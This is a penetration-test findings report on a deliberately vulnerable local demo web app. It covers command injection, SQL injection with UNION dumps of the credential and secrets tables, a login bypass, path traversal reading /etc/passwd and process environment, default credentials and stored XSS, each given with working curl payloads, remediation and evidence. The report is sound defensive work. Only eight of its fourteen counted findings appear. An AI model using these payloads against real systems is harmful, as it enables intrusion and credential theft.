# Findings Report

Generated: 2026-12-14 20:16:05

Total findings: 14

## Summary

- critical: 1
- high: 4
- medium: 2
- low: 3
- info: 4

- candidate: 1
- verified: 10
- fixed: 0
- false_positive: 3
- accepted_risk: 0

## Findings

### fnd_1daed55f - OS command injection via host parameter on /ping

- Severity: critical
- CVSS: 9.8
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-78
- OWASP: A03:2021
- Endpoint: http://127.0.0.1:18080/ping
- Parameter: host
- Assets: ast_21a41152, ast_6925081f
- Verified at: 2026-12-14 20:11:09
- Verified by: Nikola Proofix

#### Preconditions

None - endpoint is unauthenticated and reachable from the network.

#### Reproduction

1) GET http://127.0.0.1:18080/ping?host=127.0.0.1 -> body "127.0.0.1".
2) GET http://127.0.0.1:18080/ping?host=127.0.0.1%3Becho%20exocomp-probe -> body "127.0.0.1\nexocomp-probe" (HTTP 200, 24 bytes). The injected shell metacharacter is executed by the server.

#### Impact

Unauthenticated remote code execution as the webapp service user: full read/write of the filesystem reachable by the service, ability to run arbitrary commands, exfiltrate application data, and pivot inside the container/network.

#### Remediation

Never pass user input to a shell. Use subprocess with an argument list (no shell=True) and strict allow-list validation of the host value (e.g. IPv4/IPv6 literal or resolvable hostname regex), and drop the ping diagnostic endpoint from production.

#### Evidence

- ev_17baac98: Command injection PoC: injected '; echo exocomp-probe' is executed
  - SHA-256: b23c1c5c81da69673ec4eb6ef9237fb5e802d266f18eccd105901a01799b440d
  - Size: 505 B
  - Command: curl -sS -i -m 15 "http://127.0.0.1:18080/ping?host=127.0.0.1%3Becho%20exocomp-probe"
- ev_6c7bff14: Go reproduction test: TestOSCommandInjectionViaPingHost (fnd_1daed55f)
  - SHA-256: 4de029872fa0f7cfc776b79ed4440308f2a53b4bc9dca11dfb0f8a5287b4e7c0
  - Size: 4220 B
- ev_b076341c: Captured responses: baseline /ping, ;echo exocomp-probe, ;id, ;uname -s
  - SHA-256: 6d311f4822a07fe94ce0cfb9da7648e9e96bb0c3859cfdade3d28514102e0264
  - Size: 1643 B
- ev_78dd816b: Test run: fnd_1daed55f command-injection reproduction (exit 0)
  - SHA-256: e0ac801f89c5291e0bc7c5d5f4b0299f157f1cc9a1bdbf5e64ae3d078591f428
  - Size: 976 B
  - Command: go -C ./work/repro-1 test -v -count=1 ./findings/fnd_1daed55f/...
  - Exit code: 0
  - Environment: GO_BIN=go1.27.4 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=./work/repro-1/evidence
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images returned 0 images; tests executed directly in the sandbox host against 127.0.0.1:18080)

### fnd_0240baab - SQL injection in q parameter on /search (raw SQLite error on single quote)

- Severity: high
- CVSS: 7.5
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-89
- OWASP: A03:2021
- Endpoint: http://127.0.0.1:18080/search
- Parameter: q
- Assets: ast_6f1c8a56, ast_6925081f
- Verified at: 2026-12-14 20:11:18
- Verified by: Nikola Proofix

#### Preconditions

None - endpoint is unauthenticated and reachable from the network.

#### Reproduction

1) GET http://127.0.0.1:18080/search?q=Welcome -> 200, returns note #1.
2) GET http://127.0.0.1:18080/search?q=%27 -> HTTP 500 text/plain body: SQL error: unrecognized token: "'" - proof that the parameter is concatenated into the SQL statement (SQLite error wording). Only error-based evidence was collected; no data extraction was performed by the scanner.

#### Impact

Unauthenticated SQL injection in the notes search: an attacker can alter the query, read arbitrary rows from the application database (e.g. users/credentials tables) and likely bypass authentication or extract the hidden note referenced on the index page.

#### Remediation

Use parameterised queries / bound parameters (e.g. sqlite3 execute with placeholders) instead of string concatenation, and return a generic error page rather than raw database error text.

#### Evidence

- ev_6d1b7a87: SQLi evidence: single quote in q returns raw SQLite error (HTTP 500)
  - SHA-256: 17a015040ecc68c9ff66ea27dc307a987f2b818b21d806b5ef9ceec430532bbc
  - Size: 800 B
  - Command: curl -sS -i -m 10 "http://127.0.0.1:18080/search?q=%27"
- ev_ccc95051: Escalation: UNION injection extracts the secrets table (flag), not only a SQL error
  - SHA-256: 2c1d3d2f7bb53c392fb90bd9a290b36bbe7864a93746ef3ad843a1b55363f8a5
  - Size: 628 B
  - Command: curl -sS -i 'http://127.0.0.1:18080/search?q=%27%20AND%201%3D0%20UNION%20SELECT%20id%2C%20%27%5Bsecrets%5D%27%2C%20flag%20FROM%20secrets%20--%20'
- ev_d1148a9f: Escalation: sqlite_master dump enumerates users/secrets/comments/notes tables
  - SHA-256: 882d30a8d33285b759e5798d11d298f1b4c6d2f00273ea44156e41ef6e323d15
  - Size: 1295 B
  - Command: curl -sS -i 'http://127.0.0.1:18080/search?q=%27%20AND%201%3D0%20UNION%20SELECT%201%2C%27%5Bschema%5D%27%2C%20group_concat%28name%7C%7C%27%3A%27%7C%7Csql%29%20FROM%20sqlite_master%20WHERE%20type%3D%27table%27%20--%20'
- ev_2076ffa2: Go reproduction test: TestSQLInjectionInSearchQ (fnd_0240baab)
  - SHA-256: fdc1fa159ddf83699a01b26e99f50cf1bae66ac14bf2458b1fdad6e48137e14a
  - Size: 5235 B
- ev_aad9c7b0: Captured responses: error-based, baseline, boolean TRUE/FALSE, UNION data-access, reflection control
  - SHA-256: 69de1bb9dc52f2d5679b194a746d69d12877969c1f901560ef578145cb5ba811
  - Size: 4613 B
- ev_404cc598: Test run: fnd_0240baab SQL-injection reproduction (exit 0)
  - SHA-256: 4385f2051c015be090e6516412aabad4419b344494bb031b8ec6b26f82891288
  - Size: 1524 B
  - Command: go -C ./work/repro-1 test -v -count=1 ./findings/fnd_0240baab/...
  - Exit code: 0
  - Environment: GO_BIN=go1.27.4 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=./work/repro-1/evidence
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images returned 0 images; tests executed directly in the sandbox host against 127.0.0.1:18080)
- ev_18b555ca: Round-2 impact evidence: /search UNION SELECT flag FROM secrets returned #1 [secrets]: EXOCOMP{webapp_path_traversal} (channel c)
  - SHA-256: 505351011ce051fb6951d408a5c2dee4686977b3f81ddab865753a6b22292157
  - Size: 1938 B
- ev_4dcb5be4: Go PoC: TestCaptureDemoFlag (read-only capture of DEMO_FLAG via /search UNION SELECT secrets)
  - SHA-256: eed352104c115250e4d3b376e66eaa36e1d0213402c5e57279493a5f5b99bfc4
  - Size: 4322 B
- ev_939cff13: Test run: round-2 DEMO_FLAG capture (exit 0)
  - SHA-256: fad79256ff352553053fba665605863041ff9b1b1a9e9ed0758213b7b3f1da8f
  - Size: 1016 B
  - Command: go -C ./work/repro-2 test -v -count=1 ./findings/flag_capture/
  - Exit code: 0
  - Environment: GO_BIN=go1.27.4-X:nodwarf5 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=<module>/evidence (default, not set explicitly)
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images: 0 images available); tests executed directly on the sandbox host against http://127.0.0.1:18080
  - Environment: network=loopback only to the single in-scope asset; no outbound network used

### fnd_269dca93 - Path traversal / arbitrary file read via file parameter on /download

- Severity: high
- CVSS: 7.5
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-22
- OWASP: A01:2021
- Endpoint: http://127.0.0.1:18080/download
- Parameter: file
- Assets: ast_b382103e, ast_6925081f
- Verified at: 2026-12-14 20:11:13
- Verified by: Nikola Proofix

#### Preconditions

None - endpoint is unauthenticated and reachable from the network.

#### Reproduction

1) GET http://127.0.0.1:18080/download?file=welcome.txt -> 48 bytes "Welcome to the exocomp-demos vulnerable webapp."
2) GET http://127.0.0.1:18080/download?file=../../../../etc/passwd -> HTTP 200, Content-Type: application/octet-stream, 839 bytes containing the host /etc/passwd file (root, daemon, www-data, nobody accounts).

#### Impact

Unauthenticated arbitrary file read on the server filesystem: disclosure of credentials, configuration, source code and any file readable by the service user (demonstrated with /etc/passwd, which revealed the local account list).

#### Remediation

Resolve the requested filename against a fixed base directory and verify the cleaned absolute path still starts with that base directory (or map request names to an allow-list of downloadable files). Reject path separators and ".." sequences.

#### Evidence

- ev_5231fce8: Path traversal PoC: ../../../../etc/passwd returned by /download
  - SHA-256: 0fce581467f66a6456a3a0adb586e597e7bc0025347c26c1769816c4da2a2027
  - Size: 1321 B
  - Command: curl -sS -i -m 10 "http://127.0.0.1:18080/download?file=../../../../etc/passwd"
- ev_10dc5df9: Traversal reaches /proc/self/environ - DEMO_FLAG secret disclosed unauthenticated
  - SHA-256: 1b9abacea834e0e8c19b7463a6e53c22f528cec5f8a7b1bca03ba22e085f889c
  - Size: 571 B
  - Command: curl -sS -i 'http://127.0.0.1:18080/download?file=/proc/self/environ'
- ev_9084fd19: /proc/self/cmdline discloses the server's own script path (/app/server.py)
  - SHA-256: 459e57bd16075a09b9648e42b400d358ee40b11fd090ea50cfc8da3a3cbdfc77
  - Size: 186 B
  - Command: curl -sS -i 'http://127.0.0.1:18080/download?file=/proc/self/cmdline'
- ev_4c44f7fc: Objective file /tmp/flag.txt (FLAG_PATH) readable in one request
  - SHA-256: 03ea135b163678399ac077ae5ec3288ce4128ac41b20c75bc7b89f08d899aa12
  - Size: 195 B
  - Command: curl -sS -i 'http://127.0.0.1:18080/download?file=/tmp/flag.txt'
- ev_48d76b08: Traversal reads the application's own source (/app/server.py, 9910 bytes)
  - SHA-256: 654a5755a201fa237fd5dd34dd52839501d825023fd1a86eba5288b107ecf8dc
  - Size: 9910 B
- ev_36006941: Go reproduction test: TestPathTraversalViaDownloadFile (fnd_269dca93)
  - SHA-256: 0bd2d0569c8bb673642e9d7d41a634a60b50f227cee9a97ad26411e960f97ef8
  - Size: 3876 B
- ev_67eb82b3: Captured responses: welcome.txt (contrast), ../../../../etc/passwd, non-existent name (control)
  - SHA-256: 108f0539a3b51a71f77b0800490cf1d3c7a89eb0a05ae381fdac80a06d1bf7fe
  - Size: 2238 B
- ev_66ddd0bd: Test run: fnd_269dca93 path-traversal reproduction (exit 0)
  - SHA-256: 7eb59e0414b902cce8ec45f20853eab4c8088943a5a68256b5f893479b638519
  - Size: 1234 B
  - Command: go -C ./work/repro-1 test -v -count=1 ./findings/fnd_269dca93/...
  - Exit code: 0
  - Environment: GO_BIN=go1.27.4 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=./work/repro-1/evidence
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images returned 0 images; tests executed directly in the sandbox host against 127.0.0.1:18080)
- ev_f19c9332: Go PoC: TestCaptureDemoFlag (read-only capture of DEMO_FLAG via /tmp/flag.txt and /proc/self/environ)
  - SHA-256: eed352104c115250e4d3b376e66eaa36e1d0213402c5e57279493a5f5b99bfc4
  - Size: 4322 B
- ev_b111b63d: Round-2 impact evidence: DEMO_FLAG=EXOCOMP{webapp_path_traversal} read via /download /tmp/flag.txt (channel a) and /proc/self/environ (channel b)
  - SHA-256: 505351011ce051fb6951d408a5c2dee4686977b3f81ddab865753a6b22292157
  - Size: 1938 B
- ev_d137dee3: Test run: round-2 DEMO_FLAG capture (exit 0)
  - SHA-256: fad79256ff352553053fba665605863041ff9b1b1a9e9ed0758213b7b3f1da8f
  - Size: 1016 B
  - Command: go -C ./work/repro-2 test -v -count=1 ./findings/flag_capture/
  - Exit code: 0
  - Environment: network=loopback only to the single in-scope asset; no outbound network used
  - Environment: GO_BIN=go1.27.4-X:nodwarf5 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=<module>/evidence (default, not set explicitly)
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images: 0 images available); tests executed directly on the sandbox host against http://127.0.0.1:18080

### fnd_5bc79984 - Hardcoded plaintext default credentials (admin/admin, alice/wonderland) seeded by the application

- Severity: high
- CVSS: 7.5
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-798
- OWASP: A07:2021
- Endpoint: http://127.0.0.1:18080/login
- Parameter: username, password
- Assets: ast_c93d7c04, ast_0f9c182f
- Verified at: 2026-12-14 20:15:15
- Verified by: Mira Proofeix

#### Preconditions

None. Applies on a fresh deployment: init_db() seeds the users table whenever it is empty.

#### Reproduction

1) Read the disclosed source (see finding fnd_269dca93 for the traversal):
   curl -sS 'http://127.0.0.1:18080/download?file=/app/server.py'
   init_db() contains: (1, "admin", "admin", "admin"), (2, "alice", "wonderland", "user") inserted with a plaintext password column.

2) Single non-brute-force login check with the default pair from the source:
   curl -sS -i -X POST --data-urlencode 'username=admin' --data-urlencode 'password=admin' http://127.0.0.1:18080/login
   -> HTTP/1.0 200 OK, body contains "<p>Welcome, admin (admin).</p>"  (role = admin)

3) Plaintext storage confirmed by dumping the table (see finding fnd_b72f64c8):
   POST /login username=' OR 1=0 UNION SELECT 1,(SELECT group_concat(username||':'||password||':'||role) FROM users),'x' --  password=x
   -> "Welcome, admin:admin:admin,alice:wonderland:user (x)."

#### Impact

Two live account/password pairs are hardcoded into the deployed application (admin/admin with role admin, alice/wonderland with role user) and are stored and compared in plaintext in the SQLite users table. The admin/admin pair authenticates successfully in one request, so any attacker who guesses the most common default credential pair (or reads the source, which is also disclosed) obtains administrator-level identity. Plaintext storage means the credentials are also exposed by any database read: they were dumped through the /search and /login SQL injections. Credential reuse across environments makes the exposure persistent.

#### Remediation

Remove hardcoded credentials from init_db(); provision accounts from a secret store or require out-of-band first-run setup with a forced password change. Store passwords as salted argon2id/bcrypt/scrypt hashes (never plaintext, never reversible), compare with a constant-time verify function, and enforce a password policy. Detect and block default-credential logins, and lock out / rate limit repeated failures.

#### Counterevidence

No brute-force or wordlist guessing was performed; the only password attempted was admin/admin, taken verbatim from the disclosed source (single request). No protected functionality exists behind the login, so the credentials do not unlock additional application capability by themselves.

#### Evidence

- ev_02c8c489: Default credential admin/admin authenticates (single request, no guessing)
  - SHA-256: 2efc85a024b7c79d6c618b795c73c622d04b17d05bc222ca9054250b50f13b80
  - Size: 564 B
  - Command: curl -sS -i -X POST --data-urlencode 'username=admin' --data-urlencode 'password=admin' http://127.0.0.1:18080/login
- ev_b753e6aa: Source evidence: init_db() seeds hardcoded plaintext users
  - SHA-256: 59c8e6827aa43586548ebb77fe0d71c7c0b5e0450adea140937c11e0a58acaad
  - Size: 4497 B
- ev_b33c1bdb: Go reproduction test: TestDefaultCredentials (fnd_5bc79984)
  - SHA-256: a5cd96cbdde9854da4abf945a50e7354070b6ea32e2659b0ebf4d9adc73a65ab
  - Size: 2333 B
- ev_78dc6159: Round-2 single login request admin/admin -> Welcome, admin (admin); source init_db() seed confirmed
  - SHA-256: a177f4af1becd0b142bdb665018904bafac8ea2892e05de4ccf224e0b92bd047
  - Size: 806 B
- ev_a1ef8d06: Test run: fnd_5bc79984 default-credential reproduction (exit 0)
  - SHA-256: 65249f44073d085bf921673f94ca878ae1968064cfe0037c2f633e7995cc40eb
  - Size: 503 B
  - Command: go -C ./work/repro-2 test -v -count=1 ./findings/fnd_5bc79984/
  - Exit code: 0
  - Environment: GO_BIN=go1.27.4-X:nodwarf5 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=<module>/evidence (default, not set explicitly)
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images: 0 images available); tests executed directly on the sandbox host against http://127.0.0.1:18080
  - Environment: network=loopback only to the single in-scope asset; no outbound network used

### fnd_b72f64c8 - SQL injection in POST /login (username and password) enables authentication bypass and plaintext credential disclosure

- Severity: high
- CVSS: 9.1
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-89
- OWASP: A03:2021
- Endpoint: http://127.0.0.1:18080/login
- Parameter: username, password
- Assets: ast_c93d7c04, ast_00117abf
- Verified at: 2026-12-14 20:15:11
- Verified by: Mira Proofeix

#### Preconditions

None. Unauthenticated network access to POST /login over HTTP. No cookies, session or credentials required.

#### Reproduction

1) Baseline (verifies the oracle discriminates):
   curl -sS -i -X POST --data-urlencode 'username=admin' --data-urlencode 'password=wrongpassword' http://127.0.0.1:18080/login
   -> HTTP/1.0 200 OK, body contains "<p>Invalid credentials.</p>"

2) Authentication bypass (username parameter):
   curl -sS -i -X POST --data-urlencode "username=' OR '1'='1' --" --data-urlencode 'password=x' http://127.0.0.1:18080/login
   -> HTTP/1.0 200 OK, body contains "<p>Welcome, admin (admin).</p>"
   Any password value works.

3) Authentication bypass (password parameter, independent injection point):
   curl -sS -i -X POST --data-urlencode 'username=alice' --data-urlencode "password=' OR '1'='1" http://127.0.0.1:18080/login
   -> HTTP/1.0 200 OK, body contains "<p>Welcome, admin (admin).</p>"

4) Error-based confirmation:
   curl -sS -i -X POST --data-urlencode "username=admin'" --data-urlencode 'password=x' http://127.0.0.1:18080/login
   -> HTTP/1.0 500 Internal Server Error, body "SQL error: unrecognized token: \"x'\""

5) Data extraction (full plaintext credential dump) - uses the same UNION technique as the /search finding:
   curl -sS -i -X POST --data-urlencode "username=' OR 1=0 UNION SELECT 1,(SELECT group_concat(username||':'||password||':'||role) FROM users),'x' --" --data-urlencode 'password=x' http://127.0.0.1:18080/login
   -> HTTP/1.0 200 OK, body contains "<p>Welcome, admin:admin:admin,alice:wonderland:user (x).</p>"

#### Impact

Complete bypass of the authentication check: any password is accepted for the first user row in the table, returning "Welcome, admin (admin)" and disclosing the username and role. Because the query result is echoed back, the same injection is a two-parameter UNION/SELECT oracle that dumps every account and its plaintext password from the users table ("admin:admin:admin,alice:wonderland:user") without any credential guessing. An unauthenticated attacker therefore obtains full plaintext credentials for all accounts, which are additionally reusable against any other system where the same secrets are used. Attacker cost is one unauthenticated HTTP request.

#### Remediation

Use a parameterised/prepared statement instead of f-string interpolation, e.g. connection.execute("SELECT id, username, role FROM users WHERE username = ? AND password = ?", (username, password)). Store passwords with a memory-hard KDF (argon2id/bcrypt/scrypt) instead of plaintext comparison; return a single generic "Invalid credentials" message with no SQL error text; never echo query results (username/role) that are derived from injectable input; and serve the login form over TLS.

#### Counterevidence

Mitigating factors recorded as facts: (a) the application issues no session cookie or token and performs no authorization checks on any route, so a successful bypass grants no access to protected functionality - the demonstrable impact is credential/oracle disclosure; (b) the endpoint is served over cleartext HTTP only (already recorded as fnd_35d21755).

#### Evidence

- ev_3c4cbb60: Baseline: wrong password for existing user is rejected (Invalid credentials)
  - SHA-256: 0bb5b23243c701a268a864d2a3de4b276126180b8981d42bd6a62629549b3d0f
  - Size: 561 B
  - Command: curl -sS -i -X POST --data-urlencode 'username=admin' --data-urlencode 'password=wrongpassword' http://127.0.0.1:18080/login
- ev_d423f022: Authentication bypass: username=' OR '1'='1' -- returns Welcome, admin (admin)
  - SHA-256: 5823653a09e777020cf6004d6abde96ef953319cbc8f1701fb9d70123eacf81f
  - Size: 564 B
  - Command: curl -sS -i -X POST --data-urlencode "username=' OR '1'='1' --" --data-urlencode 'password=x' http://127.0.0.1:18080/login
- ev_7d4c2b5a: UNION extraction through the same injection dumps all plaintext credentials
  - SHA-256: 3455990e18e56497891839cdee392f07af7256be7894e9937a2ef089cc81bb49
  - Size: 594 B
  - Command: curl -sS -i -X POST --data-urlencode "username=' OR 1=0 UNION SELECT 1,(SELECT group_concat(username||':'||password||':'||role) FROM users),'x' --" --data-urlencode 'password=x' http://127.0.0.1:18080/login
- ev_1dae19a9: White-box confirmation: handle_login() interpolates both parameters unescaped
  - SHA-256: 59c8e6827aa43586548ebb77fe0d71c7c0b5e0450adea140937c11e0a58acaad
  - Size: 4497 B
- ev_021de340: Go reproduction test: TestLoginSQLInjection (fnd_b72f64c8)
  - SHA-256: 020f058422ea908bb5a3e59accc78d243470978c1c0b9cbf19089f2f4b007379
  - Size: 4501 B
- ev_8fd4f993: Round-2 captured live responses: baseline, username bypass, password bypass, error-based, users-table UNION extraction
  - SHA-256: a1c76e598d4d7b4996a47255b48aae7218773e5500559939ee722034ad3a41de
  - Size: 3082 B
- ev_8559083c: Test run: fnd_b72f64c8 login SQLi reproduction (exit 0)
  - SHA-256: d38b65bc157332f786214d199a7ec480938b57d33f3611419305ec9333e47bae
  - Size: 1261 B
  - Command: go -C ./work/repro-2 test -v -count=1 ./findings/fnd_b72f64c8/
  - Exit code: 0
  - Environment: GO_BIN=go1.27.4-X:nodwarf5 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=<module>/evidence (default, not set explicitly)
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images: 0 images available); tests executed directly on the sandbox host against http://127.0.0.1:18080
  - Environment: network=loopback only to the single in-scope asset; no outbound network used

### fnd_35d21755 - Login credentials and form submissions are accepted over cleartext HTTP with no TLS listener

- Severity: medium
- CVSS: 5.3
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-319
- OWASP: A02:2021
- Endpoint: http://127.0.0.1:18080/login
- Assets: ast_ee2c99b9, ast_00117abf, ast_82660a3b
- Verified at: 2026-12-14 20:11:25
- Verified by: Nikola Proofix

#### Preconditions

Attacker positioned to observe or alter traffic to the service (same host/container namespace, or a network path if the listener is bound beyond loopback).

#### Reproduction

1) Confirm HTTP only: nmap -sT -Pn -p 18080 --script ssl-cert,ssl-enum-ciphers 127.0.0.1 -> port open, no certificate/cipher output. 2) curl -k https://127.0.0.1:18080/ -> TLS handshake fails. 3) fingerprintx -t 127.0.0.1:18080 --json -> {"tls":false,"protocol":"http"}. 4) curl -sS -D - -o out.txt http://127.0.0.1:18080/ -> HTTP/1.0 with no Strict-Transport-Security header. 5) The root document contains <form method="post" action="/login"> with input name="password" type="password", i.e. credentials are designed to be POSTed over this cleartext channel.

#### Impact

The application exposes a username/password login form and a comment-posting form but only serves plaintext HTTP on port 18080; there is no TLS listener and no HSTS. Any credential or comment content submitted is readable and modifiable by an on-path observer. Impact in this engagement is bounded because the listener is bound to loopback (127.0.0.1), but the finding applies directly if the service is ever exposed beyond loopback.

#### Remediation

Terminate TLS in front of the application (or wrap the socket with ssl.SSLContext in the http.server), redirect all plaintext requests to HTTPS, and add Strict-Transport-Security once TLS is in place. Bind to loopback only if the service is genuinely local-only.

#### Counterevidence

Reproducer note (verified, impact bounded): the listener is bound to 127.0.0.1 only, so an on-path attacker would have to be positioned on the same host/network namespace; the practical impact is therefore conditional on the service being exposed beyond loopback. Credential interception was NOT demonstrated - no valid credentials exist in scope, so the proof rests on the absence of a TLS listener (tls: first record does not look like a TLS handshake), the cleartext delivery of the password login form, and a plaintext-answered POST /login (empty credentials, non-persistent).

#### Evidence

- ev_ec0fc861: Index page exposes a cleartext POST login form (password input)
  - SHA-256: 7ea5021730260dc1ce661f5bba2bf1632d82be5f781f4d9cf413abff8d3f4fe2
  - Size: 1188 B
  - Command: curl -sS -o ./work/recon-threat/scans/root.body.txt http://127.0.0.1:18080/
- ev_09f58b96: No TLS listener on 18080 (nmap ssl scripts, curl https, tlsx, fingerprintx)
  - SHA-256: 4ccf7d2e7da640238a0b6456a61e4ae5529bfd7a10b89253ad904d86be4670f2
  - Size: 727 B
- ev_fff4c43e: Go reproduction test: TestCleartextHTTPNoTLSListener (fnd_35d21755)
  - SHA-256: d8a151059de89dd87777cc3dcb83dd2688dd827d45878f53752f548324844c28
  - Size: 4791 B
- ev_37fb4871: Captured: TLS handshake failure + plaintext login form and plaintext POST /login
  - SHA-256: abd7d571d25e98fb16d5a888f2faad2c538e9aa4eec303f964b2bb8426e89cf0
  - Size: 2683 B
- ev_edaf7087: Test run: fnd_35d21755 cleartext / no-TLS reproduction (exit 0)
  - SHA-256: fed1f2dec0f17bbe086f34546d52e1a95754889114e1d51f9f17462de53b117d
  - Size: 1562 B
  - Command: go -C ./work/repro-1 test -v -count=1 ./findings/fnd_35d21755/...
  - Exit code: 0
  - Environment: REPRO_EVIDENCE_DIR=./work/repro-1/evidence
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images returned 0 images; tests executed directly in the sandbox host against 127.0.0.1:18080)
  - Environment: GO_BIN=go1.27.4 linux/amd64

### fnd_e3a972cf - Stored XSS: comment body is rendered unescaped on the index page (source-confirmed, write not executed)

- Severity: medium
- CVSS: 6.1
- Status: candidate
- Confidence: unverified
- Proof basis: static_unexecuted
- CWE: CWE-79
- OWASP: A03:2021
- Endpoint: http://127.0.0.1:18080/comment
- Parameter: body
- Assets: ast_dda22487, ast_2b789ffb, ast_0f9c182f

#### Preconditions

Requires a single authorized POST to /comment to insert the payload. This precondition could NOT be satisfied during this engagement because data writes were prohibited by the rules of engagement, so the finding is unverified by dynamic PoC and must be validated by the reproducer.

#### Reproduction

SOURCE-ONLY - the write step was NOT executed (no data writes permitted).

Preconditions: explicit human authorization for one POST to /comment.

1) Confirm the sink (read-only):
   curl -sS 'http://127.0.0.1:18080/download?file=/app/server.py'
   handle_index() builds the comment list as:
     f"<li><strong>{html.escape(row['author'])}</strong>: {row['body']}</li>"
   -> author escaped, body raw; the page is served with Content-Type: text/html.

2) Confirm the storage path (read-only source review):
   do_POST /comment -> handle_comment(form.get("author","anonymous"), form.get("body",""))
   -> parameterised INSERT with the verbatim body; no authentication, no CSRF token.

3) Confirm the rendering context (read-only):
   curl -sS 'http://127.0.0.1:18080/'
   -> <ul><li><strong>demo</strong>: Hello from the demo webapp.</li></ul>

4) Expected confirmation step for the reproducer (ONLY with a write authorization):
   curl -sS -i -X POST --data-urlencode 'author=probe' --data-urlencode 'body=<b>RSXMARKER123</b>' http://127.0.0.1:18080/comment
   curl -sS 'http://127.0.0.1:18080/'    # literal <b>RSXMARKER123</b> in the HTML => stored XSS confirmed

#### Impact

An unauthenticated attacker can store arbitrary HTML/JavaScript that is then rendered unescaped inside the comment list of the index page "/" for every visitor. The author field is escaped but the body field is not, and there is no authentication, no CSRF token and no sanitisation on POST /comment, so the payload persists in the SQLite comments table until it is removed. A victim visiting "/" executes the attacker's script in the application origin, enabling defacement, phishing and any action the application allows. Compromise is persistent across sessions and restarts of the visitor.

#### Counterevidence

NOT dynamically validated: the human explicitly declined all data writes to the target, so POST /comment was never issued and no payload was ever stored. The finding rests on the disclosed source plus the observed rendering context of "/". Also note the application issues no session cookies and stores no authentication state, so classic session-theft impact does not apply; realistic impact is script execution in any visitor's browser context for this origin (defacement, drive-by actions, credential phishing on this origin).

#### Evidence

- ev_bf091d3a: Sink/storage analysis: body emitted raw into text/html on /, author escaped
  - SHA-256: ee66b053f87fb0ae6b394dc604207dcbe0d2c3f45de1df0b2e46787c5152d0ad
  - Size: 3193 B
- ev_4128595f: Full application source as retrieved read-only via /download traversal
  - SHA-256: 654a5755a201fa237fd5dd34dd52839501d825023fd1a86eba5288b107ecf8dc
  - Size: 9910 B

### fnd_73041ca3 - Absolute filesystem path disclosure in /download error messages (leaks /app/files deployment root)

- Severity: low
- CVSS: 3.7
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-209
- OWASP: A05:2021
- Endpoint: http://127.0.0.1:18080/download
- Parameter: file
- Assets: ast_568923b8, ast_b382103e
- Verified at: 2026-12-14 20:15:18
- Verified by: Mira Proofeix

#### Preconditions

None. Unauthenticated GET request; the path is disclosed in an ordinary 404 response.

#### Reproduction

1) curl -sS -i 'http://127.0.0.1:18080/download?file=..%2F..%2Fnonexistent-probe-xyz.txt'
   -> HTTP/1.0 404 Not Found
      Cannot read ../../nonexistent-probe-xyz.txt: [Errno 2] No such file or directory: '/app/files/../../nonexistent-probe-xyz.txt'

The response leaks the absolute path '/app/files/../../nonexistent-probe-xyz.txt', revealing BASE_DIR=/app and FILES_DIR=/app/files.

2) Cross-check with the disclosed source: FILES_DIR = os.path.join(BASE_DIR, "files") with BASE_DIR = "/app".
   curl -sS 'http://127.0.0.1:18080/download?file=/proc/self/cmdline' -> python  /app/server.py

#### Impact

Any failed download returns the raw Python OSError message including the fully resolved filesystem path of the requested file, e.g. '/app/files/../../nonexistent-probe-xyz.txt'. This discloses the application deployment root (/app), the static file directory (/app/files) and the container filesystem layout without authentication, which directly assists an attacker in chaining the path traversal (fnd_269dca93) to reach application source and secrets. It also reveals that absolute paths and '..' segments are passed to open() unvalidated, advertising the traversal defect.

#### Remediation

Return a generic "not found" response for any unreadable file and never echo the underlying OSError or the resolved path. Resolve the requested name against FILES_DIR with os.path.realpath() and reject anything whose realpath is not inside the static directory, then log the detailed error server-side only.

#### Counterevidence

The same absolute path is derivable from the more severe path traversal finding (fnd_269dca93), so this issue adds little incremental risk on its own and should be remediated together with it. Recorded because it is observable without any traversal payload (a plain 404 response discloses it).

#### Evidence

- ev_12f5f49d: 404 error body discloses resolved absolute path /app/files/../../nonexistent-probe-xyz.txt
  - SHA-256: 411935cc87d7a6b7033fa2c295c68eb363bc33841615187e022939b2929421de
  - Size: 300 B
  - Command: curl -sS -i 'http://127.0.0.1:18080/download?file=..%2F..%2Fnonexistent-probe-xyz.txt'
- ev_2ed02ace: Go reproduction test: TestDownloadErrorPathDisclosure (fnd_73041ca3)
  - SHA-256: f010b80385b7521ff70191d4903a848ea26117d8d2e9bc828636e747b59373b2
  - Size: 1705 B
- ev_d93f97d7: Round-2 captured live 404 body leaking absolute path /app/files/../../nonexistent-probe-xyz.txt
  - SHA-256: 51f69b6a9126f20c699ae1dfa5c4125091294cc584bb58465d95ad532c11b3db
  - Size: 511 B
- ev_8523f806: Test run: fnd_73041ca3 path-disclosure reproduction (exit 0)
  - SHA-256: 2cc28a5ace139e9d9e7ad4761c5002f9fbde9d84aa93ccdf6a56c799e6a0ac15
  - Size: 428 B
  - Command: go -C ./work/repro-2 test -v -count=1 ./findings/fnd_73041ca3/
  - Exit code: 0
  - Environment: GO_BIN=go1.27.4-X:nodwarf5 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=<module>/evidence (default, not set explicitly)
